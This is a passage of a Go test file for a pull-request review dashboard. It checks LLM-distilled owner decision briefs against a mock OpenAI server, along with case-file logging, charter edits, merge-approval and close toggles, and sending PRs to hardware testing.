		t.Fatalf("linkifyBriefIssueRefs over-linked self or existing link: %q", linked)
	}

	// 3. End-to-end async distillation with mock OpenAI server + local SQLite referenced PR #262 lookup.
	var capturedPrompt atomic.Value
	mockLLM := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		userMsg := ""
		for _, m := range req.Messages {
			if m.Role == "user" {
				userMsg = m.Content
			}
		}
		var reply string
		if strings.Contains(userMsg, "Final Merge-Ready Review Report:") {
			reply = "Fuses expert-parallel rank filtering directly into the top-k routing kernel so narrow graphs avoid an extra mask pass.\n\n- **Single fused pass:** Removes the standalone post-routing mask launch.\n- **Runtime rank input:** Reads the rank ordinal from a device tensor instead of recompiling per rank."
		} else if strings.Contains(userMsg, "PR #252:") {
			reply = `{"needed": false}`
		} else {
			capturedPrompt.Store(userMsg)
			reply = `{
				"needed": true,
				"contention": "Whether to stop compiling CUDA graphs during export and bump the saved model file format to v3 to save memory.",
				"essence": "Today, model export retains compiled graphs — a precaution from [#262] after a multi-GPU Kimi failure — and writes format v2. This PR drops that retention by default to cut memory use and introduces format v3 for tighter weight packing, which requires an owner call on compatibility and failure timing.",
				"paths": [
					{
						"label": "Path A — Approve both changes as the new default",
						"pros": ["Cuts export memory and shrinks sparse weight artifacts."],
						"cons": ["GPU driver errors surface later at load time instead of export ([#262]).", "Older runtimes cannot read v3 model files."]
					},
					{
						"label": "Path B — Keep current guarantees or make opt-in",
						"pros": ["Preserves export-time checks and full v2 compatibility."],
						"cons": ["Keeps higher export memory usage by default."]
					}
				]
			}`
		}
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{
				{"message": map[string]any{"role": "assistant", "content": reply}},
			},
		})
	}))
	defer mockLLM.Close()

	e := newEnv(t)
	gh := &recordingMergeGH{
		conflicts: []github.OpenPRConflict{{
			Number: 829, Title: "feat(export): defer graph executables, pack sparse initializers",
			Author: "jcartu", HeadSHA: "166b5b08225c9ceb39354a9938bdb7189130ebc0", BaseRef: "main", Mergeable: "MERGEABLE",
		}},
	}
	e.ui.gh = gh
	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	p, err := e.st.CreateProvider(store.ProviderEdit{
		Name:     "MockPool",
		Kind:     store.KindOpenAI,
		Endpoint: mockLLM.URL,
		Key:      "test-key",
	}, derek)
	if err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetProviderModels(p.ID, []string{"deepseek-4.1-flash-1017"}); err != nil {
		t.Fatal(err)
	}
	if err := e.st.LendProvider(p, []int64{ws.ID}, derek); err != nil {
		t.Fatal(err)
	}
	ceBody, _ := json.Marshal(workflow.CaseEntrySettings{
		Entry:    "Actor={decision:actor} | Path={decision:path}\n{run:question}",
		Finalize: true,
	})
	g := workflow.Graph{
		Defaults: workflow.ModelDefaults{
			Agent: workflow.ModelRef{Provider: p.ID, Model: "deepseek-4.1-flash-1017"},
		},
		Nodes: []workflow.Node{
			{ID: "od1", Type: workflow.PROwnerDecision, Name: "Owner Decision"},
			{ID: "ceod1", Type: workflow.CaseEntry, Name: "Record Re-review Trigger", Settings: ceBody},
		},
		Links: []workflow.Link{
			{From: "od1", Out: "out", To: "ceod1", In: "in"},
		},
	}
	rawG, _ := json.Marshal(g)
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.PR, 0, string(rawG), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.PR, true, derek); err != nil {
		t.Fatal(err)
	}

	// Seed prior merged PR #262 in local items table so distillOwnerBriefAsync can look it up!
	if err := e.st.SaveItem(ws.ID, store.Item{
		Number: 262, Kind: "pr", State: "closed", Merged: true, Author: "lukealonso",
		Title: "Retain CUDA graph executables and resource owners during export",
		Body:  "A reported Kimi K3.1 TP16 failure on a second long request motivated retaining compiled CUDA executables during export.",
	}, nil); err != nil {
		t.Fatal(err)
	}

	// Seed PR #829 (genuine owner decision) and PR #252 (false positive to be filtered via needed:false).
	c829, run829, _ := seedPRReview(t, e, ws, 829, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "feat(export): defer graph executables, pack sparse initializers", author: "jcartu", association: "CONTRIBUTOR",
		headSHA: "166b5b08225c9ceb39354a9938bdb7189130ebc0", reviewedSHA: "166b5b08225c9ceb39354a9938bdb7189130ebc0",
		summary: "### Recommendation: Request Changes\n\n## Blockers\n1. **Record explicit maintainer sign-off for reversing #262 and bumping format_version to 3** (helios/src/core/schema.rs:183, schema.rs:183, AGENTS.md:205-208)\n   - Reverses #262 and introduces format v3.",
		risk:    "high",
	})
	_ = e.st.UpsertPRQueueReview(ws.ID, 829, store.PRQueueReviewUpdate{
		CaseUUID:      c829.UUID,
		ReviewedSHA:   "166b5b08225c9ceb39354a9938bdb7189130ebc0",
		RunID:         run829,
		ReviewedAt:    time.Now().UTC(),
		ReviewSummary: "### Recommendation: Request Changes\n\nNeeds sign-off.",
		ReviewReport:  "### Recommendation: Request Changes\n\n## Blockers\n1. **Record explicit maintainer sign-off for reversing #262 and bumping format_version to 3** (helios/src/core/schema.rs:183, schema.rs:183, AGENTS.md:205-208)\n   - Reverses #262 and introduces format v3.",
		HasMergeRisk:  true,
		MergeRisk:     "high",
	})

	c252, run252, _ := seedPRReview(t, e, ws, 252, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "perf: SM121 L2 window budget", author: "bob", association: "CONTRIBUTOR",
		headSHA: "2522522522522522522522522522522522522522", reviewedSHA: "2522522522522522522522522522522522522522",
		summary: "### Recommendation: Request Changes\n\n## Blockers\n1. **Maintainer sign-off optional note** — nice to have only.",
		risk:    "low",
	})
	_ = e.st.UpsertPRQueueReview(ws.ID, 252, store.PRQueueReviewUpdate{
		CaseUUID:      c252.UUID,
		ReviewedSHA:   "2522522522522522522522522522522522522522",
		RunID:         run252,
		ReviewedAt:    time.Now().UTC(),
		ReviewSummary: "### Recommendation: Request Changes\n\nOptional.",
		ReviewReport:  "### Recommendation: Request Changes\n\n## Blockers\n1. **Maintainer sign-off optional note** — nice to have only.",
		HasMergeRisk:  true,
		MergeRisk:     "low",
	})

	// First visit triggers async distillation for #829 and #252 WITHOUT rendering raw Blocker text!
	c := e.signIn("derek")
	code, firstHTML := c.get("/w/o/r/merge-ready?show=decisions")
	if code != http.StatusOK || !strings.Contains(firstHTML, "Preparing plain-English executive brief") {
		t.Fatalf("expected initial page to show pending-brief notice; code=%d", code)
	}
	if strings.Contains(firstHTML, "Record explicit maintainer sign-off for reversing") {
		t.Fatalf("must NOT render raw Blocker fallback before plain-English executive brief is ready")
	}

	// Wait for both background distillations to cache v2 briefs in SQLite.
	waitFor(t, "v2 owner briefs cached", func() bool {
		v829, _ := e.st.CaseValues(c829.UUID)
		v252, _ := e.st.CaseValues(c252.UUID)
		_, ok1 := parseCachedOwnerBrief(v829["merge_ready:owner_brief"], "166b5b08225c9ceb39354a9938bdb7189130ebc0")
		_, ok2 := parseCachedOwnerBrief(v252["merge_ready:owner_brief"], "2522522522522522522522522522522522522522")
		return ok1 && ok2
	})

	// Verify the prompt fed to the model included #262's actual title & body from local SQLite!
	gotPrompt, _ := capturedPrompt.Load().(string)
	if !strings.Contains(gotPrompt, "Retain CUDA graph executables and resource owners during export") || !strings.Contains(gotPrompt, "Kimi K3.1 TP16") {
		t.Fatalf("expected distillation prompt to include local SQLite context for referenced #262; got:\n%s", gotPrompt)
	}

	// Second visit renders the executive brief for #829, suppresses #252, and deduplicates nuance chips!
	code, execHTML := c.get("/w/o/r/merge-ready?show=decisions")
	if code != http.StatusOK {
		t.Fatalf("GET ?show=decisions after distill: %d", code)
	}
	for _, want := range []string{
		"Point of Contention",
		"Whether to stop compiling CUDA graphs during export",
		"Essence",
		`name="path" value="1"`,
		`name="path" value="2"`,
		"Path A — Approve both changes as the new default",
		"Path B — Keep current guarantees or make opt-in",
		"Cuts export memory and shrinks sparse weight artifacts.",
		"Older runtimes cannot read v3 model files.",
		`href="https://github.com/o/r/issues/262"`,
		"AGENTS.md:205-208",
		`href="https://github.com/o/r/blob/166b5b08225c9ceb39354a9938bdb7189130ebc0/helios/src/core/schema.rs#L183"`,
		"Edit Workspace Charter",
	} {
		if !strings.Contains(execHTML, want) {
			t.Fatalf("executive brief page missing %q", want)
		}
	}
	if strings.Count(execHTML, ">schema.rs:183 ↗<") != 1 {
		t.Fatalf("expected schema.rs:183 nuance chip exactly once, got %d", strings.Count(execHTML, ">schema.rs:183 ↗<"))
	}
	if strings.Contains(execHTML, "SM121 L2 window budget") {
		t.Fatalf("false-positive PR #252 (needed=false) must be suppressed from Pending Decisions")
	}
	if strings.Contains(execHTML, "Preparing plain-English executive brief") {
		t.Fatalf("cached executive brief must not show pending-brief indicator")
	}

	// 4. Verify shorthand "Path B" resolution & grounding helper (when user selects no radio and types "Path B").
	vals829, _ := e.st.CaseValues(c829.UUID)
	cb829, ok := parseCachedOwnerBrief(vals829["merge_ready:owner_brief"], "166b5b08225c9ceb39354a9938bdb7189130ebc0")
	if !ok {
		t.Fatalf("missing cached brief for #829")
	}
	resolvedB := resolveChosenOwnerPath(cb829, 0, "Path B")
	if resolvedB == nil || !strings.Contains(resolvedB.Label, "Keep current guarantees") {
		t.Fatalf("expected shorthand 'Path B' to resolve to Path B, got %+v", resolvedB)
	}
	caseTextB, charterB := formatGroundedOwnerDecision("Derek Yates (derek)", "2026-12-07 17:04 UTC", "166b5b0", cb829, resolvedB, "Path B")
	for _, want := range []string{"**Owner Decision by Derek Yates (derek)** on 2026-12-07 17:04 UTC", "Path B — Keep current guarantees", "Decision Context Presented", "Point of Contention", "Whether to stop compiling CUDA graphs"} {
		if !strings.Contains(caseTextB, want) {
			t.Fatalf("grounded Case File text missing %q:\n%s", want, caseTextB)
		}
	}
	if !strings.Contains(charterB, "Path B — Keep current guarantees") || !strings.Contains(charterB, "Whether to stop compiling CUDA graphs") {
		t.Fatalf("grounded Charter bullet missing resolved path/contention: %q", charterB)
	}

	// 5. One-click Path A submission via JSON (in-place UX) with EMPTY textarea saves actor + Path A + presented context!
	reqDec, _ := http.NewRequest("POST", e.srv.URL+"/w/o/r/merge-ready/829/decision", strings.NewReader(url.Values{
		"csrf": {c.csrf()},
		"sha":  {"166b5b08225c9ceb39354a9938bdb7189130ebc0"},
		"from": {"/w/o/r/merge-ready?show=decisions"},
		"path": {"1"},
	}.Encode()))
	reqDec.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	reqDec.Header.Set("Accept", "application/json")
	respDec, err := c.c.Do(reqDec)
	if err != nil {
		t.Fatal(err)
	}
	decJSON, _ := io.ReadAll(respDec.Body)
	respDec.Body.Close()
	if respDec.StatusCode != http.StatusOK || !strings.Contains(string(decJSON), `"ok":true`) || !strings.Contains(string(decJSON), `"run_id":`) {
		t.Fatalf("JSON one-click Path A POST failed or did not trigger re-review: code=%d body=%q", respDec.StatusCode, string(decJSON))
	}
	waitFor(t, "owner decision re-review workflow done", func() bool {
		runs, _ := e.st.WorkflowRuns(ws.ID, 10)
		for _, r := range runs {
			if r.EventNode == "od1" && r.Item == 829 {
				return r.Status == "done"
			}
		}
		return false
	})
	gotCase829, _ := e.st.CaseByNumber(ws.ID, 829)
	for _, want := range []string{
		"Owner Decision by derek",
		"Selected:** Path A — Approve both changes as the new default",
		"Decision Context Presented:",
		"Whether to stop compiling CUDA graphs during export",
		"Cuts export memory and shrinks sparse weight artifacts.",
		"Agreeing to a direction is **not** approval to merge as submitted",
		"Actor=derek | Path=Path A — Approve both changes as the new default",
		"NOT blanket approval to merge as submitted",
	} {
		if !strings.Contains(gotCase829.Contents, want) {
			t.Fatalf("one-click Path A case entry / re-review missing %q:\n%s", want, gotCase829.Contents)
		}
	}

	// 5b. Verify Dismissing an owner decision logs the actor in Case File AND does NOT trigger a re-review!
	reqDis, _ := http.NewRequest("POST", e.srv.URL+"/w/o/r/merge-ready/252/decision", strings.NewReader(url.Values{
		"csrf":   {c.csrf()},
		"sha":    {"2522522522522522522522522522522522522522"},
		"action": {"dismiss"},
	}.Encode()))
	reqDis.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	reqDis.Header.Set("Accept", "application/json")
	respDis, err := c.c.Do(reqDis)
	if err != nil {
		t.Fatal(err)
	}
	respDis.Body.Close()
	if respDis.StatusCode != http.StatusOK {
		t.Fatalf("JSON dismiss POST failed: code=%d", respDis.StatusCode)
	}
	gotCase252, _ := e.st.CaseByNumber(ws.ID, 252)
	if !strings.Contains(gotCase252.Contents, "Owner Adjudication Dismissed by derek") {
		t.Fatalf("expected dismissal actor logged in Case File, got:\n%s", gotCase252.Contents)
	}
	if runs252, _ := e.st.WorkflowRuns(ws.ID, 20); len(runs252) > 0 {
		for _, r := range runs252 {
			if r.EventNode == "od1" && r.Item == 252 {
				t.Fatalf("Decline / Dismiss must NOT trigger an Owner Decision re-review run (got run #%d)", r.ID)
			}
		}
	}

	// 5c. Verify AcceptPRQueueTest clears a recommended test immediately without lifting a prior failure.
	if err := e.st.SetPRQueueTestRecommendation(ws.ID, 829, c829.UUID, "166b5b08225c9ceb39354a9938bdb7189130ebc0", "Run export smoke test"); err != nil {
		t.Fatal(err)
	}
	if err := e.st.AcceptPRQueueTest(ws.ID, 829, c829.UUID, "166b5b08225c9ceb39354a9938bdb7189130ebc0"); err != nil {
		t.Fatal(err)
	}
	_, afterAcceptHTML := c.get("/w/o/r/merge-ready?show=decisions")
	if strings.Contains(afterAcceptHTML, "Run export smoke test") {
		t.Fatalf("accepted hardware test must disappear from Recommended Hardware Tests immediately")
	}
	// Prior failure must NOT be lifted by AcceptPRQueueTest.
	if err := e.st.SetPRQueueTestReport(ws.ID, 829, c829.UUID, "166b5b08225c9ceb39354a9938bdb7189130ebc0", "**Verdict:** FAIL — OOM"); err != nil {
		t.Fatal(err)
	}
	if err := e.st.AcceptPRQueueTest(ws.ID, 829, c829.UUID, "166b5b08225c9ceb39354a9938bdb7189130ebc0"); err != nil {
		t.Fatal(err)
	}
	qsAfterFail, _ := e.st.GetPRQueueState(ws.ID, 829)
	if qsAfterFail.TestOutcome != "failed" {
		t.Fatalf("AcceptPRQueueTest must never lift a prior failed outcome, got %q", qsAfterFail.TestOutcome)
	}

	// 6. Charter modal JSON endpoints (GET /charter.json + POST /charter with Accept: application/json).
	code, cjson := c.get("/w/o/r/charter.json")
	if code != http.StatusOK || !strings.Contains(cjson, `"rev":1`) {
		t.Fatalf("GET /charter.json failed: code=%d body=%q", code, cjson)
	}
	reqSave, _ := http.NewRequest("POST", e.srv.URL+"/w/o/r/charter", strings.NewReader(url.Values{
		"csrf":     {c.csrf()},
		"base_rev": {"1"},
		"body":     {"# Charter\n\nUpdated directly from modal."},
	}.Encode()))
	reqSave.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	reqSave.Header.Set("Accept", "application/json")
	respSave, err := c.c.Do(reqSave)
	if err != nil {
		t.Fatal(err)
	}
	saveBody, _ := io.ReadAll(respSave.Body)
	respSave.Body.Close()
	if respSave.StatusCode != http.StatusOK || !strings.Contains(string(saveBody), `"rev":2`) {
		t.Fatalf("JSON POST /charter failed: code=%d body=%q", respSave.StatusCode, string(saveBody))
	}
	gotCh, _ := e.st.Charter(ws.ID, 0)
	if gotCh.Rev != 2 || !strings.Contains(gotCh.Body, "Updated directly from modal.") {
		t.Fatalf("Charter not updated via modal API: rev=%d body=%q", gotCh.Rev, gotCh.Body)
	}

	// 7. Regression guard: mergeready.js must NEVER read form.action directly (shadowed by <button name="action">).
	_, jsBody := c.get("/static/mergeready.js")
	if strings.Contains(jsBody, "form.action") {
		t.Fatalf("mergeready.js must use form.getAttribute('action') / setAttribute, never form.action (clobbered by <button name=\"action\">)")
	}

	// 8. Verify Merge-Ready-only plain-English Overview distillation (backfills Ready PRs on demand,
	// skips Changes Requested PRs, and invalidates cleanly on newer head_sha).
	c901, run901, _ := seedPRReview(t, e, ws, 901, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "feat: fuse EP rank filtering into route_topk", author: "alice", association: "CONTRIBUTOR",
		headSHA: "9019019019019019019019019019019019019001", reviewedSHA: "9019019019019019019019019019019019019001",
		summary: "### Recommendation: Ready To Merge\n\nClean and verified.",
		risk:    "low",
	})
	_ = e.st.SaveFiles(ws.ID, 901, []store.ItemFile{{Path: "flashinfer/b12x/route_topk.py", Additions: 45, Deletions: 12}})
	_ = e.st.UpsertPRQueueReview(ws.ID, 901, store.PRQueueReviewUpdate{
		CaseUUID:      c901.UUID,
		ReviewedSHA:   "9019019019019019019019019019019019019001",
		RunID:         run901,
		ReviewedAt:    time.Now().UTC(),
		ReviewSummary: "### Recommendation: Ready To Merge\n\nClean and verified.",
		ReviewReport:  "### Recommendation: Ready To Merge\n\n## Walkthrough\n- Fused EP rank filter into route_topk.\n\n## Blockers\nNone.",
		HasMergeRisk:  true,
		MergeRisk:     "low",
	})
	c902, run902, _ := seedPRReview(t, e, ws, 902, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "wip: noisy draft still needing fixes", author: "bob", association: "CONTRIBUTOR",
		headSHA: "9029029029029029029029029029029029029002", reviewedSHA: "9029029029029029029029029029029029029002",
		summary: "### Recommendation: Changes Requested\n\nNeeds fixes.",
		risk:    "medium",
	})
	_ = e.st.UpsertPRQueueReview(ws.ID, 902, store.PRQueueReviewUpdate{
		CaseUUID:      c902.UUID,
		ReviewedSHA:   "9029029029029029029029029029029029029002",
		RunID:         run902,
		ReviewedAt:    time.Now().UTC(),
		ReviewSummary: "### Recommendation: Changes Requested\n\nNeeds fixes.",
		ReviewReport:  "### Recommendation: Changes Requested\n\n## Overview\nShould NOT show while Changes Requested.\n\n## Blockers\n1. Broken.",
		HasMergeRisk:  true,
		MergeRisk:     "medium",
	})

	// Visiting /merge-ready?show=all kicks off async overview distillation ONLY for Ready PR #901.
	_, _ = c.get("/w/o/r/merge-ready?show=all")
	waitFor(t, "ready PR #901 patch overview cached", func() bool {
		vals, _ := e.st.CaseValues(c901.UUID)
		_, ok := parseCachedPatchOverview(vals["merge_ready:patch_overview"], "9019019019019019019019019019019019019001")
		return ok
	})
	// Changes Requested PR #902 must NOT have an overview cached or rendered!
	vals902, _ := e.st.CaseValues(c902.UUID)
	if vals902["merge_ready:patch_overview"] != "" {
		t.Fatalf("Changes Requested PR #902 must not trigger Merge-Ready overview distillation")
	}
	_, changesHTML := c.get("/w/o/r/merge-ready?show=changes")
	if strings.Contains(changesHTML, "<summary>Overview</summary>") {
		t.Fatalf("Changes Requested tab must NOT show Merge-Ready Overview drawer")
	}
	// Ready PR #901 renders the distilled plain-English collapsed Overview drawer cleanly!
	code, readyHTML := c.get("/w/o/r/merge-ready?show=all")
	if code != http.StatusOK || !strings.Contains(readyHTML, "<summary>Overview</summary>") || !strings.Contains(readyHTML, "Fuses expert-parallel rank filtering directly into the top-k routing kernel") {
		t.Fatalf("expected collapsed Overview drawer on Ready PR #901; code=%d", code)
	}
	// Stale commit SHA invalidates the cached overview automatically.
	vals901, _ := e.st.CaseValues(c901.UUID)
	if _, ok := parseCachedPatchOverview(vals901["merge_ready:patch_overview"], "ffffffffffffffffffffffffffffffffffffffff"); ok {
		t.Fatalf("expected cached patch overview to invalidate on newer head_sha")
	}
}

func TestMergeApprovedAndSendToTestRequired(t *testing.T) {
	e := newEnv(t)
	sha1 := "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
	sha2 := "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
	gh := &recordingMergeGH{
		conflicts: []github.OpenPRConflict{
			{Number: 910, Title: "feat: batch kv cache compaction", Author: "alice", HeadSHA: sha1, BaseRef: "main", Mergeable: "MERGEABLE"},
			{Number: 920, Title: "perf: gb10 graph replay fast path", Author: "bob", HeadSHA: sha2, BaseRef: "main", Mergeable: "MERGEABLE"},
		},
	}
	e.ui.gh = gh
	derek := e.user("derek", true)
	ws, err := e.st.CreateWorkspace("o/r", derek, "flare-autobot", "tok-good")
	if err != nil {
		t.Fatal(err)
	}
	// Register an online hardware machine (NOT pinned by ID on the Testing canvas — uses any_machine: true!).
	m, _, err := e.st.AddMachine(ws.ID, "cn7", derek)
	if err != nil {
		t.Fatal(err)
	}
	e.ui.live.set(m.ID, protocol.Status{})
	rawJSON := func(v any) json.RawMessage { b, _ := json.Marshal(v); return b }

	// Save a live Testing canvas using any_machine: true (no hardcoded machine IDs).
	tg := workflow.Graph{
		Nodes: []workflow.Node{
			{ID: "treq1", Type: workflow.TestRequested, Name: "Test Requested"},
			{ID: "teng1", Type: workflow.Agent, Name: "Test Engineer", Settings: rawJSON(workflow.AgentSettings{
				Persona:     "custom",
				AnyMachine:  true,
				MaxTurns:    10,
				MaxMinutes:  10,
				Instruction: "Run maintainer test: {run:question}",
				Goal:        "Report verdict.",
			})},
		},
		Links: []workflow.Link{
			{From: "treq1", Out: "out", To: "teng1", In: "in"},
		},
	}
	rawTG, _ := json.Marshal(tg)
	if _, err := e.st.SaveWorkflow(ws.ID, workflow.Testing, 0, string(rawTG), derek); err != nil {
		t.Fatal(err)
	}
	if err := e.st.SetWorkflowLive(ws.ID, workflow.Testing, true, derek); err != nil {
		t.Fatal(err)
	}

	c910, run910, _ := seedPRReview(t, e, ws, 910, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "feat: batch kv cache compaction", author: "alice", association: "CONTRIBUTOR",
		headSHA: sha1, reviewedSHA: sha1,
		summary: "### Recommendation: Ready To Merge\n\nLooks great.",
		risk:    "low",
	})
	_ = e.st.SaveFiles(ws.ID, 910, []store.ItemFile{{Path: "helios/src/kv.rs", Additions: 30, Deletions: 5}})
	_ = e.st.UpsertPRQueueReview(ws.ID, 910, store.PRQueueReviewUpdate{
		CaseUUID: c910.UUID, ReviewedSHA: sha1, RunID: run910, ReviewedAt: time.Now().UTC(),
		ReviewSummary: "### Recommendation: Ready To Merge\n\nLooks great.",
		ReviewReport:  "### Recommendation: Ready To Merge\n\nLooks great.",
		HasMergeRisk:  true, MergeRisk: "low",
	})

	c920, run920, _ := seedPRReview(t, e, ws, 920, struct {
		title, author, association, headSHA, reviewedSHA string
		draft                                            bool
		labels                                           []string
		explore, summary, risk, riskConf, valueProp      string
		finalModel, lensModel, superModel                string
	}{
		title: "perf: gb10 graph replay fast path", author: "bob", association: "CONTRIBUTOR",
		headSHA: sha2, reviewedSHA: sha2,
		summary: "### Recommendation: Ready To Merge\n\nSolid.",
		risk:    "medium",
	})
	_ = e.st.SaveFiles(ws.ID, 920, []store.ItemFile{{Path: "ignition/graph.py", Additions: 80, Deletions: 12}})
	_ = e.st.UpsertPRQueueReview(ws.ID, 920, store.PRQueueReviewUpdate{
		CaseUUID: c920.UUID, ReviewedSHA: sha2, RunID: run920, ReviewedAt: time.Now().UTC(),
		ReviewSummary: "### Recommendation: Ready To Merge\n\nSolid.",
		ReviewReport:  "### Recommendation: Ready To Merge\n\nSolid.",
		HasMergeRisk:  true, MergeRisk: "medium",
	})

	c := e.signIn("derek")

	// 1. Toggle Merge Approved ON for #910 and #920 via JSON API.
	for _, tc := range []struct {
		num int
		sha string
	}{{910, sha1}, {920, sha2}} {
		form := url.Values{"csrf": {c.csrf()}, "sha": {tc.sha}, "approved": {"1"}}
		req, _ := http.NewRequest(http.MethodPost, e.srv.URL+fmt.Sprintf("/w/o/r/merge-ready/%d/merge-approve", tc.num), strings.NewReader(form.Encode()))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Header.Set("Accept", "application/json")
		resp, err := c.c.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK || !strings.Contains(string(b), `"approved":true`) {
			t.Fatalf("merge-approve #%d failed: code=%d body=%s", tc.num, resp.StatusCode, string(b))
		}
	}

	// 2. Verify ?show=approved lists both PRs and /merge-ready/approved-prompt formats the agent prompt cleanly.
	code, appHTML := c.get("/merge-ready?show=approved")
	if code != http.StatusOK || !strings.Contains(appHTML, "#910") || !strings.Contains(appHTML, "#920") || !strings.Contains(appHTML, "Copy Agent Prompt for Approved Merges") {
		t.Fatalf("GET /merge-ready?show=approved missing expected PRs or copy button; code=%d", code)
	}
	pcode, promptText := c.get("/merge-ready/approved-prompt")
	if pcode != http.StatusOK {
		t.Fatalf("GET /merge-ready/approved-prompt: code=%d", pcode)
	}
	for _, want := range []string{
		"I have approved the following PRs for merging into their respective repositories.",
		"### o/r",
		"- #910 — feat: batch kv cache compaction (https://github.com/o/r/pull/910)",
		"Approved SHA: " + sha1,
		"Files: helios/src/kv.rs",
		"- #920 — perf: gb10 graph replay fast path (https://github.com/o/r/pull/920)",
	} {
		if !strings.Contains(promptText, want) {
			t.Fatalf("approved-prompt missing %q;\ngot:\n%s", want, promptText)
		}
	}

	// 3. Verify SHA invalidation: if a newer commit arrives on #910, parseMergeApproval returns false.
	vals910, _ := e.st.CaseValues(c910.UUID)
	if _, ok := parseMergeApproval(vals910["merge_ready:merge_approved"], "cccccccccccccccccccccccccccccccccccccccc"); ok {
		t.Fatalf("expected Merge Approved to invalidate on newer head_sha")
	}

	// 3b. Toggle "Close" ON for #920 via JSON API: MUST enforce mutual exclusion (clears Merge Approved on #920),
	//     render #920 under ?show=close, show combined "Copy Agent Prompt (1 Merge · 1 Close)", and emit BOTH sections in prompt!
	{
		form := url.Values{"csrf": {c.csrf()}, "sha": {sha2}, "closed": {"1"}}
		req, _ := http.NewRequest(http.MethodPost, e.srv.URL+"/w/o/r/merge-ready/920/close-queue", strings.NewReader(form.Encode()))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Header.Set("Accept", "application/json")
		resp, err := c.c.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK || !strings.Contains(string(b), `"closed":true`) || !strings.Contains(string(b), `"cleared_other":true`) {
			t.Fatalf("close-queue #920 failed or did not enforce mutual exclusion: code=%d body=%s", resp.StatusCode, string(b))
		}
	}
	vals920, _ := e.st.CaseValues(c920.UUID)
	if vals920["merge_ready:merge_approved"] != "" {
		t.Fatalf("checking Close on #920 must clear merge_ready:merge_approved, got %q", vals920["merge_ready:merge_approved"])
	}
	if _, ok := parseMergeApproval(vals920["merge_ready:close_queued"], "dddddddddddddddddddddddddddddddddddddddd"); ok {
		t.Fatalf("expected Close flag to invalidate on newer head_sha")
	}
	_, closeHTML := c.get("/merge-ready?show=close")
	for _, want := range []string{"#920", "Copy Agent Prompt (1 Merge · 1 Close)", "is-close-queued"} {
		if !strings.Contains(closeHTML, want) {
			t.Fatalf("GET /merge-ready?show=close missing %q", want)
		}
	}
	_, bothPrompt := c.get("/merge-ready/approved-prompt")
	for _, want := range []string{
		"## Approved for Merge",
		"- #910 — feat: batch kv cache compaction (https://github.com/o/r/pull/910)",
		"Approved SHA: " + sha1,
		"## Queued to Close",
		"- #920 — perf: gb10 graph replay fast path (https://github.com/o/r/pull/920)",
		"Head SHA: " + sha2,
	} {
		if !strings.Contains(bothPrompt, want) {
			t.Fatalf("combined merge+close prompt missing %q;\ngot:\n%s", want, bothPrompt)
		}
	}

	// 4. Send #920 to Test via the modal POST (stay=1, post_gh=1, note="Verify CUDA graph replay on GB10"):
	//    - posts "Maintainer has requested testing: Verify CUDA graph replay on GB10" on GitHub
	//    - clears Merge Approved & Close on #920
	//    - moves #920 OUT of Ready to merge and INTO Testing required (?show=testing)!
	// Pause workspace so the queued Testing workflow stays active for inspection.
	_ = e.st.SetMaintenanceMode(ws, true, derek)
	tcode, tloc, _ := c.post("/w/o/r/merge-ready/920/test", url.Values{
		"csrf":    {c.csrf()},
		"from":    {"/w/o/r/merge-ready"},
		"stay":    {"1"},
		"post_gh": {"1"},
		"note":    {"Verify CUDA graph replay on GB10"},
	})
	if tcode != http.StatusSeeOther || !strings.Contains(tloc, "Testing+Required") {
		t.Fatalf("POST /merge-ready/920/test: code=%d loc=%q", tcode, tloc)
	}
	foundGHComment := false
	for _, cm := range gh.postedComments {
		if cm.num == 920 && cm.body == "Maintainer has requested testing: Verify CUDA graph replay on GB10" {
			foundGHComment = true
		}
	}
	if !foundGHComment {
		t.Fatalf("expected GitHub comment 'Maintainer has requested testing: Verify CUDA graph replay on GB10'; got %+v", gh.postedComments)
	}
	// #920 must now be OUT of Ready to merge and OUT of approved-prompt, and IN Testing required!
	_, readyHTML := c.get("/w/o/r/merge-ready?show=ready")
	if strings.Contains(readyHTML, "perf: gb10 graph replay fast path") {
		t.Fatalf("PR #920 marked Testing Required must NOT remain in Ready to merge tab")
	}
	_, testingHTML := c.get("/w/o/r/merge-ready?show=testing")
	for _, want := range []string{"#920", "Testing Required", "Verify CUDA graph replay on GB10"} {
		if !strings.Contains(testingHTML, want) {
			t.Fatalf("GET ?show=testing missing %q", want)
		}
	}
